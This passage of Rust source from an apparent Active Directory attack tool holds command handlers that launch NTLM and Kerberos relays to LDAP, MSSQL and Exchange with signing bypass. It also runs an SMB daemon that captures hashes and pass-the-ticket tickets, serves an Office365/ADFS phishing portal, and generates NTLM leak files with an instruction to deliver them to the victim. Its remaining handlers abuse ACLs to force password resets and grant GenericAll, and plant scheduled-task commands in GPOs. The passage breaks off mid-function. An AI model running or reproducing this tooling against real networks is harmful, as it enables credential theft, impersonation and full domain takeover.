                    // Support protocol://host:port and host:port formats
                    let (protocol_prefix, rest) = if let Some(idx) = t.find("://") {
                        let proto = &t[..idx].to_lowercase();
                        let rest = &t[idx + 3..];
                        let protocol = match proto.as_str() {
                            "smb" => Protocol::Smb,
                            "http" => Protocol::Http,
                            "https" => Protocol::Https,
                            "ldap" => Protocol::Ldap,
                            "ldaps" => Protocol::Ldaps,
                            "mssql" => Protocol::Mssql,
                            "msmq" => Protocol::Msmq,
                            "smtp" => Protocol::Smtp,
                            "imap" => Protocol::Imap,
                            "exchange" => Protocol::Exchange,
                            _ => return None,
                        };
                        (Some(protocol), rest)
                    } else {
                        (None, t.as_str())
                    };
                    let parts: Vec<&str> = rest.split(':').collect();
                    let ip = parts[0].to_string();
                    let port = parts.get(1).and_then(|p| p.parse().ok()).unwrap_or(
                        match protocol_prefix {
                            Some(Protocol::Smb) => 445,
                            Some(Protocol::Https) => 443,
                            Some(Protocol::Ldaps) => 636,
                            Some(Protocol::Mssql) => 1433,
                            Some(Protocol::Msmq) => 1801,
                            Some(Protocol::Smtp) => 587,
                            Some(Protocol::Imap) => 143,
                            _ => 80,
                        },
                    );
                    let addr: SocketAddr = format!("{}:{}", ip, port).parse().ok()?;
                    let protocol = protocol_prefix.unwrap_or(match port {
                        443 => Protocol::Https,
                        445 => Protocol::Smb,
                        389 | 636 => Protocol::Ldap,
                        25 | 587 => Protocol::Smtp,
                        143 => Protocol::Imap,
                        _ => Protocol::Smb,
                    });
                    Some(RelayTarget {
                        address: addr,
                        protocol,
                        username: None,
                    })
                })
                .collect();

            if relay_targets.is_empty() {
                banner::print_fail("No valid relay targets specified");
                return 1;
            }

            let config = HttpAsymmetricConfig {
                listen_ip: interface.clone(),
                listen_port: port,
                targets: relay_targets,
                socks5_proxy,
                ldap_signing_bypass: true,
                max_retries: 3,
                timeout_secs: 30,
                post_auth_command: None,
            };
            let mut relay = HttpAsymmetricRelay::new(config);
            match relay.start().await {
                Ok(_) => {
                    banner::print_success("HTTP asymmetric relay started");
                    if tokio::signal::ctrl_c().await.is_err() {
                        banner::print_fail(
                            "Failed to register Ctrl+C handler -- continuing shutdown",
                        );
                    }
                    let _ = relay.stop().await;
                    0
                }
                Err(e) => {
                    banner::print_fail(&format!("HTTP asymmetric relay failed: {}", e));
                    1
                }
            }
        }
        NtlmAction::LdapRelay {
            target,
            port,
            ldaps,
            no_signing_bypass,
            auto_coerce_targets,
            auto_coerce_listener,
            auto_coerce_domain,
            auto_coerce_user,
            auto_coerce_password,
            tls_client_cert,
            tls_client_key,
            tls_verify,
            socks5_proxy,
        } => {
            let tls_config = match load_tls_config(
                tls_client_cert.as_deref(),
                tls_client_key.as_deref(),
                tls_verify,
            ) {
                Ok(id) => id,
                Err(e) => {
                    banner::print_fail(&e);
                    return 1;
                }
            };

            let proto = if ldaps {
                Protocol::Ldaps
            } else {
                Protocol::Ldap
            };
            let addr = match format!("{}:{}", target, port).parse::<SocketAddr>() {
                Ok(a) => a,
                Err(_) => {
                    // If target has no port in the string, use the parsed port
                    let host = target.split(':').next().unwrap_or(&target);
                    let addr_str = format!("{}:{}", host, port);
                    match addr_str.parse::<SocketAddr>() {
                        Ok(a) => a,
                        Err(_) => {
                            banner::print_fail(&format!("Invalid target address: {host}:{port}"));
                            return 1;
                        }
                    }
                }
            };
            println!(
                "{} Starting LDAP{} relay to {} with GSS-SPNEGO signing bypass {}",
                "".bright_black(),
                if ldaps { "S" } else { "" },
                addr.to_string().cyan(),
                if no_signing_bypass {
                    "(disabled)"
                } else {
                    "(enabled)"
                }
            );

            let relay_targets = vec![RelayTarget {
                address: addr,
                protocol: proto,
                username: None,
            }];
            let config = RelayControllerConfig {
                interface: "0.0.0.0".to_string(),
                llmnr: false,
                nbtns: false,
                mdns: false,
                mitm6: false,
                responder: true,
                relay_targets,
                challenge: None,
                wpad_script: None,
                downgrade_auth: false,
                no_poison: false,
                ldap_signing_bypass: !no_signing_bypass,
                tls_config,
                auto_coerce_targets,
                auto_coerce_listener,
                socks5_proxy,
                http_relay_config: None,
                auto_coerce_parallel: false,
                auto_coerce_mode: "all".to_string(),
                auto_coerce_max_retries: 1,
                auto_coerce_credentials: build_coerce_creds(
                    auto_coerce_domain,
                    auto_coerce_user,
                    auto_coerce_password,
                ),
                tls_relay_config: None,
                analyze_only: false,
                poison_ip: None,
                wpad_config: None,
                post_auth_command: None,
            };
            let mut controller = RelayController::new(config);
            match controller.initialize().await {
                Ok(_) => match controller.start().await {
                    Ok(_) => {
                        banner::print_success("LDAP relay started -- listening on port 389");
                        0
                    }
                    Err(e) => {
                        banner::print_fail(&format!("LDAP relay failed: {}", e));
                        1
                    }
                },
                Err(e) => {
                    banner::print_fail(&format!("Controller init failed: {}", e));
                    1
                }
            }
        }
        NtlmAction::MssqlRelay {
            targets,
            port: _,
            query,
            no_poison,
            socks5_proxy,
        } => {
            let relay_targets = parse_relay_targets(&targets);
            if relay_targets.is_empty() {
                banner::print_fail("No valid MSSQL relay targets (use mssql://host[:1433])");
                return 1;
            }
            println!(
                "{} Starting MSSQL relay to {} target(s); SQL batch: {}",
                "".bright_black(),
                relay_targets.len(),
                query.cyan()
            );
            let config = RelayControllerConfig {
                interface: "0.0.0.0".to_string(),
                llmnr: true,
                nbtns: true,
                mdns: false,
                mitm6: false,
                responder: true,
                relay_targets,
                challenge: None,
                wpad_script: None,
                downgrade_auth: false,
                no_poison,
                ldap_signing_bypass: false,
                tls_config: None,
                auto_coerce_targets: Vec::new(),
                auto_coerce_listener: None,
                socks5_proxy,
                http_relay_config: None,
                auto_coerce_parallel: false,
                auto_coerce_mode: "all".to_string(),
                auto_coerce_max_retries: 1,
                auto_coerce_credentials: None,
                tls_relay_config: None,
                analyze_only: false,
                poison_ip: None,
                wpad_config: None,
                post_auth_command: Some(query),
            };
            let mut controller = RelayController::new(config);
            match controller.initialize().await {
                Ok(_) => match controller.start().await {
                    Ok(_) => {
                        banner::print_success(
                            "MSSQL relay started -- SQL batch armed on successful sessions",
                        );
                        0
                    }
                    Err(e) => {
                        banner::print_fail(&format!("MSSQL relay failed: {}", e));
                        1
                    }
                },
                Err(e) => {
                    banner::print_fail(&format!("Controller init failed: {}", e));
                    1
                }
            }
        }
        NtlmAction::Switcheroo {
            target,
            interface,
            port,
            modify_dn,
            attribute,
            value,
            value_hex,
            expected_victim,
            insecure_ldap_tls,
        } => {
            use overthrone_relay::ldap_reauth::LdapReauthConfig;
            use overthrone_relay::{SmbDaemon, SmbDaemonConfig, SmbDaemonMode};

            let creds = match require_creds(cli) {
                Ok(c) => c,
                Err(e) => return e,
            };
            let spec = if target.contains("://") {
                target.clone()
            } else {
                format!("ldap://{target}")
            };
            let parsed = parse_relay_targets(&[spec]);
            let Some(relay_target) = parsed.into_iter().next() else {
                banner::print_fail(&format!("Invalid LDAP target: {target}"));
                return 1;
            };
            if !matches!(relay_target.protocol, Protocol::Ldap | Protocol::Ldaps) {
                banner::print_fail("Switcheroo only relays to ldap:// or ldaps:// targets");
                return 1;
            }
            let value_bytes = match value_hex.as_deref() {
                Some(h) => match hex::decode(h.trim().trim_start_matches("0x")) {
                    Ok(v) => v,
                    Err(e) => {
                        banner::print_fail(&format!("Invalid --value-hex: {e}"));
                        return 1;
                    }
                },
                None => value.into_bytes(),
            };
            let nt_hash = match creds.nthash() {
                Some(h) => match hex::decode(h.trim().trim_start_matches("0x")) {
                    Ok(v) => Some(v),
                    Err(e) => {
                        banner::print_fail(&format!("Invalid NT hash: {e}"));
                        return 1;
                    }
                },
                None => None,
            };
            let password = creds.password().map(str::to_string);
            if nt_hash.is_none() && password.is_none() {
                banner::print_fail(
                    "Switcheroo needs a password or NT hash (Kerberos tickets are not supported)",
                );
                return 1;
            }
            let domain = if creds.domain.is_empty() {
                "CORP".to_string()
            } else {
                creds.domain.clone()
            };
            let mut reauth = LdapReauthConfig::new(
                relay_target.clone(),
                domain,
                creds.username.clone(),
                password.clone().unwrap_or_default(),
                modify_dn.clone(),
                attribute.clone(),
                value_bytes,
            );
            reauth.password = password;
            reauth.nt_hash = nt_hash;
            reauth.expected_victim = expected_victim;
            reauth.verify_tls = !insecure_ldap_tls;

            println!(
                "{} CVE-2026-70229 Switcheroo relay: SMB :{} -> signed LDAP {} (attribute {}, dn {})",
                "".bright_black(),
                port,
                relay_target.address.to_string().cyan(),
                attribute.cyan(),
                modify_dn.cyan()
            );
            let config = SmbDaemonConfig {
                listen_ip: interface,
                listen_port: port,
                challenge: None,
                mode: SmbDaemonMode::Capture,
                domain_name: "LAN".to_string(),
                socks5_proxy: None,
                capture_kerberos: false,
                krb_relay_target: None,
                ldap_reauth: Some(reauth),
            };
            let mut daemon = SmbDaemon::new(config);
            match daemon.start().await {
                Ok(_) => {
                    banner::print_success(
                        "Switcheroo relay listening -- coerced/authenticated SMB clients trigger the same-record ModifyRequest",
                    );
                    if tokio::signal::ctrl_c().await.is_err() {
                        banner::print_fail("Failed to register Ctrl+C handler");
                    }
                    daemon.stop();
                    println!(
                        "{} Captured {} credential(s)",
                        "".bright_black(),
                        daemon.get_captured_credentials().len()
                    );
                    0
                }
                Err(e) => {
                    banner::print_fail(&format!("Switcheroo relay failed: {}", e));
                    1
                }
            }
        }
        NtlmAction::SmbDaemon {
            interface,
            port,
            challenge,
            share_root,
            share_name,
            hash_format,
            output_file,
            krb5_capture,
            krb_key,
            ticket_dir,
            krb_relay,
        } => {
            if let Some(ref root) = share_root
                && !std::path::Path::new(root).is_dir()
            {
                banner::print_fail(&format!(
                    "Share root does not exist or is not a directory: {}",
                    root
                ));
                return 1;
            }
            banner::print_module_banner(if share_root.is_some() {
                "SMB SERVER (FILE SHARE)"
            } else {
                "SMB DAEMON"
            });
            println!(
                "{} Starting SMB2 daemon on {}:{}",
                "".bright_black(),
                interface.cyan(),
                port
            );

            use overthrone_relay::{Protocol, SmbDaemon, SmbDaemonConfig, SmbDaemonMode};

            // krbrelayx --relay parity: parse + validate the relay target.
            let krb_relay_target = match krb_relay.as_deref() {
                Some(spec) => {
                    let parsed = parse_relay_targets(&[spec.to_string()]);
                    let target = match parsed.into_iter().next() {
                        Some(t) => t,
                        None => {
                            banner::print_fail(&format!(
                                "--krb-relay: cannot parse '{}' (use ldap://host / ldaps://host / http://host / https://host / smb://host)",
                                spec
                            ));
                            return 1;
                        }
                    };
                    match target.protocol {
                        Protocol::Ldap
                        | Protocol::Ldaps
                        | Protocol::Http
                        | Protocol::Https
                        | Protocol::Webdav
                        | Protocol::Smb => {
                            banner::print_success(&format!(
                                "Kerberos relay armed -> {} (captured AP-REQs authenticate as the victim)",
                                target.address
                            ));
                            Some(target)
                        }
                        other => {
                            banner::print_fail(&format!(
                                "--krb-relay: protocol {other} not supported for AP-REQ forwarding; use ldap:// ldaps:// http:// https:// webdav:// smb://"
                            ));
                            return 1;
                        }
                    }
                }
                None => None,
            };
            let krb5_capture = krb5_capture || krb_relay_target.is_some();

            let mode = match share_root {
                Some(ref root) => SmbDaemonMode::FileShare {
                    share_name: share_name.clone(),
                    share_root: std::path::PathBuf::from(root),
                },
                None => SmbDaemonMode::Capture,
            };

            // Parse the optional decryption key once (plain hex -> raw bytes)
            let krb_key_bytes = match krb_key.as_deref() {
                Some(hexstr) => match hex::decode(hexstr.trim().trim_start_matches("0x")) {
                    Ok(key) => {
                        if key.len() != 16 && key.len() != 32 {
                            banner::print_fail(&format!(
                                "--krb-key must be 32 hex chars (RC4/AES128) or 64 hex chars (AES256), got {} bytes",
                                key.len()
                            ));
                            return 1;
                        }
                        banner::print_success(&format!(
                            "Kerberos ticket decryption enabled with {}-byte key",
                            key.len()
                        ));
                        Some(key)
                    }
                    Err(e) => {
                        banner::print_fail(&format!("--krb-key is not valid hex: {e}"));
                        return 1;
                    }
                },
                None => None,
            };
            if krb5_capture {
                banner::print_success(
                    "Kerberos capture enabled -- advertising krb5 SASL mech (krbrelayx mode)",
                );
                if krb_key_bytes.is_none() {
                    banner::print_info(
                        "Tickets are stored undecrypted. Provide --krb-key (krbtgt/service key) to emit pass-the-ticket .kirbi files inline.",
                    );
                }
            }
            let config = SmbDaemonConfig {
                listen_ip: interface.clone(),
                listen_port: port,
                challenge,
                mode,
                domain_name: "LAN".to_string(),
                socks5_proxy: None,
                capture_kerberos: krb5_capture,
                krb_relay_target: krb_relay_target.clone(),
                ldap_reauth: None,
            };
            if share_root.is_some() {
                banner::print_success(&format!(
                    "Serving share '{}\\{}' -> {} (credential capture active)",
                    interface,
                    share_name,
                    share_root.as_deref().unwrap_or("?")
                ));
            }
            let mut daemon = SmbDaemon::new(config);
            match daemon.start().await {
                Ok(_) => {
                    banner::print_success(
                        "SMB daemon started -- capturing credentials on port 445",
                    );
                    if tokio::signal::ctrl_c().await.is_err() {
                        banner::print_fail(
                            "Failed to register Ctrl+C handler -- continuing shutdown",
                        );
                    }
                    daemon.stop();
                    let captured = daemon.get_captured_credentials();
                    println!(
                        "{} Captured {} credential(s)",
                        "".bright_black(),
                        captured.len()
                    );

                    let mut file_lines = Vec::new();
                    for cred in &captured {
                        match hash_format {
                            SmbDaemonOutputFormat::Summary => {
                                println!(
                                    " {}\\{} - {}",
                                    cred.domain.cyan(),
                                    cred.username.green(),
                                    cred.client_ip
                                );
                            }
                            SmbDaemonOutputFormat::Hashcat => {
                                let line = cred.to_hashcat_format();
                                println!(" {}", line);
                                file_lines.push(line);
                            }
                            SmbDaemonOutputFormat::John => {
                                let line = cred.to_john_format();
                                println!(" {}", line);
                                file_lines.push(line);
                            }
                        }
                    }

                    if let Some(path) = output_file
                        && !file_lines.is_empty()
                    {
                        let contents = file_lines.join("\n") + "\n";
                        if let Err(e) = std::fs::OpenOptions::new()
                            .create(true)
                            .append(true)
                            .open(&path)
                            .and_then(|mut f| {
                                std::io::Write::write_all(&mut f, contents.as_bytes())
                            })
                        {
                            banner::print_fail(&format!("Failed to write output file: {e}"));
                        } else {
                            banner::print_success(&format!(
                                "Wrote {} hash(es) to {path}",
                                file_lines.len()
                            ));
                        }
                    }

                    // ---- Kerberos ticket capture (krbrelayx mode) ----
                    let tickets = daemon.get_captured_tickets();
                    if !tickets.is_empty() {
                        println!();
                        banner::print_success(&format!(
                            "Captured {} Kerberos ticket(s)",
                            tickets.len()
                        ));
                        if let Err(e) = std::fs::create_dir_all(&ticket_dir) {
                            banner::print_fail(&format!(
                                "Cannot create ticket dir {ticket_dir}: {e}"
                            ));
                        }
                        for (i, t) in tickets.iter().enumerate() {
                            let kind = if t
                                .sname
                                .first()
                                .map(|s| s.eq_ignore_ascii_case("krbtgt"))
                                .unwrap_or(false)
                            {
                                "TGT"
                            } else {
                                "ST"
                            };
                            println!(
                                " [{kind}] {}@{} from {} (etype {}, kvno {})",
                                t.sname.join("/").green(),
                                t.realm.cyan(),
                                t.source,
                                t.etype,
                                t.kvno
                            );

                            // Try inline decryption when a key was supplied.
                            let mut wrote_plain = false;
                            if let Some(ref key) = krb_key_bytes {
                                let info = overthrone_relay::krb_capture::TicketInfo {
                                    ticket_blob: t.ticket_blob.clone(),
                                    realm: t.realm.clone(),
                                    sname: t.sname.clone(),
                                    name_type: t.name_type,
                                    etype: t.etype,
                                    kvno: t.kvno,
                                    cipher: t.cipher.clone(),
                                };
                                if let Some(dec) =
                                    overthrone_relay::krb_capture::decrypt_ticket(&info, key)
                                {
                                    banner::print_success(&format!(
                                        "  Decrypted: client {}@{}, session key {} (etype {}) -- pass-the-ticket ready",
                                        dec.client_name.join("/"),
                                        dec.client_realm,
                                        dec.session_key_hex,
                                        dec.session_key_etype
                                    ));
                                    let path = std::path::Path::new(&ticket_dir).join(format!(
                                        "ptt_{}_{}.kirbi",
                                        i,
                                        dec.client_name.join("_")
                                    ));
                                    match std::fs::write(&path, &dec.kirbi) {
                                        Ok(_) => {
                                            banner::print_success(&format!(
                                                "  Wrote {}",
                                                path.display()
                                            ));
                                            wrote_plain = true;
                                        }
                                        Err(e) => {
                                            banner::print_fail(&format!("  Write failed: {e}"))
                                        }
                                    }
                                } else {
                                    banner::print_warn(
                                        "  Key did not decrypt ticket (wrong key or etype)",
                                    );
                                }
                            }

                            // Always write the raw capture .kirbi when no
                            // complete one was produced.
                            if !wrote_plain {
                                let path = std::path::Path::new(&ticket_dir).join(format!(
                                    "ticket_{}_{}.kirbi",
                                    i,
                                    t.realm.to_lowercase()
                                ));
                                match std::fs::write(&path, &t.kirbi) {
                                    Ok(_) => banner::print_success(&format!(
                                        "  Wrote {} (offline decrypt to complete)",
                                        path.display()
                                    )),
                                    Err(e) => banner::print_fail(&format!("  Write failed: {e}")),
                                }
                            }
                        }
                    }
                    0
                }
                Err(e) => {
                    banner::print_fail(&format!("SMB daemon failed: {}", e));
                    1
                }
            }
        }
        NtlmAction::TlsRelay {
            targets,
            port,
            interface,
            tls_cert,
            tls_key,
            mtls_client_ca,
            cbt_mode,
            socks5_proxy,
        } => {
            println!(
                "{} Starting TLS-wrapped relay on {}:{} with {} targets",
                "".bright_black(),
                interface.cyan(),
                port,
                targets.len()
            );

            use overthrone_relay::tls_relay::{CbtMode, TlsRelay, TlsRelayConfig};

            let cbt_mode_parsed = match cbt_mode.to_lowercase().as_str() {
                "passthrough" => CbtMode::Passthrough,
                "validate" => CbtMode::Validate,
                _ => CbtMode::Strip,
            };

            let relay_targets = parse_relay_targets(&targets);
            if relay_targets.is_empty() {
                banner::print_fail("No valid relay targets specified");
                return 1;
            }

            let config = TlsRelayConfig {
                listen_ip: interface.clone(),
                listen_port: port,
                tls_cert_path: tls_cert,
                tls_key_path: tls_key,
                mtls_client_ca_path: mtls_client_ca,
                targets: relay_targets,
                socks5_proxy,
                ldap_signing_bypass: true,
                max_retries: 3,
                timeout_secs: 30,
                cbt_mode: cbt_mode_parsed,
                post_auth_command: None,
            };
            let mut relay = TlsRelay::new(config);
            match relay.start().await {
                Ok(_) => {
                    banner::print_success("TLS relay started");
                    if tokio::signal::ctrl_c().await.is_err() {
                        banner::print_fail(
                            "Failed to register Ctrl+C handler -- continuing shutdown",
                        );
                    }
                    relay.stop().await;
                    0
                }
                Err(e) => {
                    banner::print_fail(&format!("TLS relay failed: {}", e));
                    1
                }
            }
        }
        NtlmAction::Exchange {
            target,
            port,
            no_tls,
            ews_path,
            mapi_path,
            prefer_mapi,
            version,
            tls_client_cert,
            tls_client_key,
            tls_verify,
            socks5_proxy,
        } => {
            println!(
                "{} Starting Exchange NTLM relay to {}{}",
                "".bright_black(),
                target.cyan(),
                if no_tls { " (plain HTTP)" } else { " (TLS)" }
            );

            use overthrone_relay::exchange::{ExchangeRelay, ExchangeRelayConfig};

            let tls_config = match load_tls_config(
                tls_client_cert.as_deref(),
                tls_client_key.as_deref(),
                tls_verify,
            ) {
                Ok(id) => id,
                Err(e) => {
                    banner::print_fail(&e);
                    return 1;
                }
            };

            let config = ExchangeRelayConfig {
                listen_ip: "0.0.0.0".into(),
                listen_port: 80,
                target_host: target.clone(),
                target_port: port,
                use_tls: !no_tls,
                ews_path: ews_path.clone(),
                mapi_path: mapi_path.clone(),
                autodiscover_path: "/autodiscover/autodiscover.xml".into(),
                oab_path: "/oab/".into(),
                prefer_mapi,
                exchange_version: match version.to_lowercase().as_str() {
                    "2013" | "exchange2013" | "exchange 2013" => {
                        overthrone_relay::exchange::ExchangeVersion::Exchange2013
                    }
                    "2016" | "exchange2016" | "exchange 2016" => {
                        overthrone_relay::exchange::ExchangeVersion::Exchange2016
                    }
                    "2019" | "exchange2019" | "exchange 2019" => {
                        overthrone_relay::exchange::ExchangeVersion::Exchange2019
                    }
                    "online" | "exchangeonline" | "exchange online" | "o365" => {
                        overthrone_relay::exchange::ExchangeVersion::ExchangeOnline
                    }
                    _ => overthrone_relay::exchange::ExchangeVersion::AutoDetect,
                },
                socks5_proxy,
                endpoint_type: overthrone_relay::exchange::ExchangeEndpoint::Auto,
                tls_config,
            };
            let mut relay = ExchangeRelay::new(config);
            match relay.start().await {
                Ok(_) => {
                    banner::print_success("Exchange relay started");
                    0
                }
                Err(e) => {
                    banner::print_fail(&format!("Exchange relay failed: {}", e));
                    1
                }
            }
        }

        NtlmAction::CaptivePortal {
            port,
            interface,
            template,
            company,
            redirect_url,
        } => {
            use overthrone_relay::captive_portal::{
                CaptivePortal, CaptivePortalConfig, CaptivePortalTemplate,
            };

            let template_enum: CaptivePortalTemplate = match template.to_lowercase().as_str() {
                "office365" => CaptivePortalTemplate::Office365,
                "adfs" => CaptivePortalTemplate::Adfs,
                _ => CaptivePortalTemplate::Generic,
            };

            let ip: std::net::IpAddr = interface
                .parse()
                .unwrap_or(std::net::IpAddr::V4(std::net::Ipv4Addr::new(0, 0, 0, 0)));

            let config = CaptivePortalConfig {
                listen_ip: ip,
                listen_port: port,
                template: template_enum,
                company_name: company.clone(),
                target_url: redirect_url.clone(),
                ..CaptivePortalConfig::default()
            };

            let mut portal = CaptivePortal::new(config);
            match portal.start() {
                Ok(_) => {
                    banner::print_success(&format!(
                        "Captive portal started on {}:{} (template: {})",
                        interface, port, template
                    ));
                    println!(" {} Press Enter to stop...", ">".bright_black());
                    let mut input = String::new();
                    let _ = std::io::stdin().read_line(&mut input);
                    let _ = portal.stop();
                    println!(" {} Captive portal stopped", "[+]".green());
                    0
                }
                Err(e) => {
                    banner::print_fail(&format!("Captive portal failed: {}", e));
                    1
                }
            }
        }
        NtlmAction::Leak {
            unc,
            output_dir,
            formats,
            bundle,
        } => {
            use overthrone_core::proto::ntlm_leak::{
                NtlmLeakFormat, generate_ntlm_leak_bundle, write_ntlm_leak_files,
            };

            banner::print_module_banner("NTLM LEAK GENERATOR");
            if let Some(dir) = &output_dir {
                banner::print_info(&format!("Output directory: {dir}"));
            }

            match (bundle, formats.is_empty()) {
                (true, true) => {
                    // base64 bundle of all formats
                    match generate_ntlm_leak_bundle(&unc) {
                        Ok(files) => {
                            banner::print_success(&format!(
                                "{} artifacts generated for {}",
                                files.len(),
                                unc.cyan()
                            ));
                            for f in &files {
                                use base64::Engine;
                                println!("--- {} ---", f.filename.bright_cyan());
                                println!(
                                    "{}",
                                    base64::engine::general_purpose::STANDARD.encode(&f.content)
                                );
                            }
                            0
                        }
                        Err(e) => {
                            banner::print_fail(&format!("Bundle failed: {e}"));
                            1
                        }
                    }
                }
                (true, false) => {
                    banner::print_fail("--bundle and --formats are mutually exclusive");
                    1
                }
                (false, _) => {
                    let selected: Vec<NtlmLeakFormat> = if formats.is_empty() {
                        NtlmLeakFormat::all().to_vec()
                    } else {
                        let mut parsed = Vec::new();
                        let mut invalid = None;
                        for f in &formats {
                            match NtlmLeakFormat::from_name(f) {
                                Some(fmt) => parsed.push(fmt),
                                None => {
                                    invalid = Some(f.clone());
                                    break;
                                }
                            }
                        }
                        if let Some(bad) = invalid {
                            banner::print_fail(&format!(
                                "Unknown format '{bad}' -- valid: library-ms, \
                                 searchconnector-ms, url, website, scf, lnk"
                            ));
                            return 1;
                        }
                        parsed
                    };

                    banner::print_info(&format!(
                        "Generating {} artifacts pointing at {} (NTLM hash capture share)",
                        selected.len(),
                        unc.cyan()
                    ));

                    match write_ntlm_leak_files(
                        output_dir.as_deref().unwrap_or("."),
                        &unc,
                        &selected,
                    ) {
                        Ok(written) => {
                            for f in written {
                                banner::print_success(&format!("wrote {}", f.display()));
                            }
                            banner::print_info(
                                "Deliver to the victim (drop box, archive, shared \
                                 folder). Captured hashes: ovt ntlm capture will pick them up.",
                            );
                            0
                        }
                        Err(e) => {
                            banner::print_fail(&format!("Write failed: {e}"));
                            1
                        }
                    }
                }
            }
        }
    }
}

// ----------------------------------------------------------
// ACL Abuse Handler
// ----------------------------------------------------------
// ACL Abuse Handler
// ----------------------------------------------------------

async fn cmd_acl(cli: &Cli, action: AclAction) -> i32 {
    use overthrone_core::proto::ldap::LdapSession;

    banner::print_module_banner("ACL ABUSE");

    let creds = match require_creds(cli) {
        Ok(c) => c,
        Err(e) => return e,
    };
    let dc = match require_dc(cli) {
        Ok(d) => d,
        Err(e) => return e,
    };

    let mut ldap = match LdapSession::connect(
        &dc,
        cli.domain.as_deref().unwrap_or(""),
        &creds.username,
        creds.password().unwrap_or(""),
        true,
    )
    .await
    {
        Ok(s) => s,
        Err(e) => {
            banner::print_fail(&format!("LDAP connect failed: {}", e));
            return 1;
        }
    };

    let result = match action {
        AclAction::ForcePassword {
            target,
            new_password,
        } => {
            println!(
                "{} Force-changing password for {} ...",
                "[*]".bright_black(),
                target.cyan()
            );
            let user_dn = match ldap.resolve_sam_to_dn(&target).await {
                Ok(dn) => dn,
                Err(e) => {
                    let msg = format!("Failed to resolve DN for '{}': {}", target, e);
                    banner::print_fail(&msg);
                    return 1;
                }
            };
            println!("{} Resolved DN: {}", "[*]".bright_black(), user_dn.cyan());
            ldap.force_change_password(&user_dn, &new_password).await
        }
        AclAction::AddMember { group, member } => {
            println!(
                "{} Adding {} to group {} ...",
                "[*]".bright_black(),
                member.cyan(),
                group.yellow()
            );
            ldap.add_member_to_group(&group, &member).await
        }
        AclAction::RemoveMember { group, member } => {
            println!(
                "{} Removing {} from group {} ...",
                "[*]".bright_black(),
                member.cyan(),
                group.yellow()
            );
            ldap.remove_member_from_group(&group, &member).await
        }
        AclAction::WriteDacl { target, trustee } => {
            println!(
                "{} Granting GenericAll to '{}' on '{}' ...",
                "[*]".bright_black(),
                trustee.cyan(),
                target.yellow()
            );
            // Resolve trustee to binary SID
            let sid_bytes = match ldap.resolve_object_sid_binary(&trustee).await {
                Ok(s) => s,
                Err(e) => {
                    banner::print_fail(&format!("Failed to resolve SID for '{}': {}", trustee, e));
                    return 1;
                }
            };
            ldap.write_dacl_grant_generic_all(&target, &sid_bytes).await
        }
        AclAction::WriteSpn { target, spn } => {
            println!(
                "{} Writing SPN '{}' on '{}' ...",
                "[*]".bright_black(),
                spn.cyan(),
                target.yellow()
            );
            ldap.write_spn(&target, &spn).await
        }
        AclAction::RemoveSpn { target, spn } => {
            println!(
                "{} Removing SPN '{}' from '{}' ...",
                "[*]".bright_black(),
                spn.cyan(),
                target.yellow()
            );
            ldap.remove_spn(&target, &spn).await
        }
        AclAction::Enum { sid } => {
            let trustee_sid = sid.unwrap_or_else(|| {
                println!(
                    "{} No SID specified, scanning all objects (may be slow)",
                    "[!]".yellow()
                );
                "*".to_string()
            });
            println!(
                "{} Enumerating abusable ACEs for SID: {}",
                "[*]".bright_black(),
                trustee_sid.cyan()
            );
            match ldap.find_abusable_acls(&trustee_sid).await {
                Ok(dacls) => {
                    if dacls.is_empty() {
                        println!("{} No abusable ACEs found", "[-]".yellow());
                    } else {
                        banner::print_success(&format!(
                            "Found {} objects with abusable ACLs",
                            dacls.len()
                        ));
                        for dacl in &dacls {
                            println!(" {} {}", "[+]".green(), dacl.object_dn.cyan());
                            for ace in &dacl.aces {
                                println!(
                                    " {} {} mask=0x{:08X} type={:?}",
                                    "ACE".yellow(),
                                    ace.trustee_sid,
                                    ace.access_mask,
                                    ace.ace_type
                                );
                            }
                        }
                    }
                    return 0;
                }
                Err(e) => {
                    banner::print_fail(&format!("ACL enum failed: {}", e));
                    return 1;
                }
            }
        }
    };

    match result {
        Ok(_) => {
            banner::print_success("ACL operation completed");
            0
        }
        Err(e) => {
            banner::print_fail(&format!("ACL operation failed: {}", e));
            1
        }
    }
}

// ----------------------------------------------------------
// GPO Abuse Handler
// ----------------------------------------------------------

async fn cmd_gpo(cli: &Cli, action: GpoAction) -> i32 {
    use overthrone_core::proto::ldap::LdapSession;

    banner::print_module_banner("GPO ABUSE");

    let creds = match require_creds(cli) {
        Ok(c) => c,
        Err(e) => return e,
    };
    let dc = match require_dc(cli) {
        Ok(d) => d,
        Err(e) => return e,
    };

    match action {
        GpoAction::Enum => {
            let mut ldap = match LdapSession::connect(
                &dc,
                cli.domain.as_deref().unwrap_or(""),
                &creds.username,
                creds.password().unwrap_or(""),
                false,
            )
            .await
            {
                Ok(s) => s,
                Err(e) => {
                    banner::print_fail(&format!("LDAP connect failed: {}", e));
                    return 1;
                }
            };
            match ldap.enumerate_gpos().await {
                Ok(gpos) => {
                    banner::print_success(&format!("Found {} GPOs", gpos.len()));
                    for g in &gpos {
                        println!(
                            " {} {} ({}) -> {}",
                            "[+]".green(),
                            g.display_name.cyan(),
                            g.cn.bright_black(),
                            g.gpc_file_sys_path.yellow()
                        );
                    }
                    0
                }
                Err(e) => {
                    banner::print_fail(&format!("GPO enum failed: {}", e));
                    1
                }
            }
        }
        GpoAction::Write {
            gpo,
            sysvol: _,
            command,
            task_name,
            user_policy,
        } => {
            use overthrone_core::proto::gpo_write;
            use overthrone_core::proto::smb::SmbSession;

            let target_dc = dc.clone();
            println!(
                "{} Writing ImmediateTask '{}' to GPO '{}' on SYSVOL ...",
                "[*]".bright_black(),
                task_name.cyan(),
                gpo.yellow()
            );
            println!(" Command: {}", command.bright_red());

            let smb = match SmbSession::connect(
                &target_dc,
                cli.domain.as_deref().unwrap_or(""),
                &creds.username,
                creds.password().unwrap_or(""),
            )
            .await
            {
                Ok(s) => s,
                Err(e) => {
                    banner::print_fail(&format!("SMB connect failed: {}", e));
                    return 1;
                }
            };

            // Resolve the SYSVOL share path to a relative path within the SYSVOL share.
            // Users pass either \\dc\SYSVOL or \\dc\SYSVOL\domain\Policies\{GUID}
            let share = "SYSVOL";
            let policy_subdir = if user_policy { "User" } else { "Machine" };
            // Always use the domain from the CLI to build the correct SYSVOL relative path.
            // The SYSVOL structure is: \\dc\SYSVOL\{domain}\Policies\{GUID}\{Machine|User}\...
            let domain = cli.domain.as_deref().unwrap_or("");
            let rel_path = if domain.is_empty() {
                format!(
                    "Policies\\{}\\{}\\Preferences\\ScheduledTasks\\ScheduledTasks.xml",
                    gpo, policy_subdir
                )
            } else {
                format!(
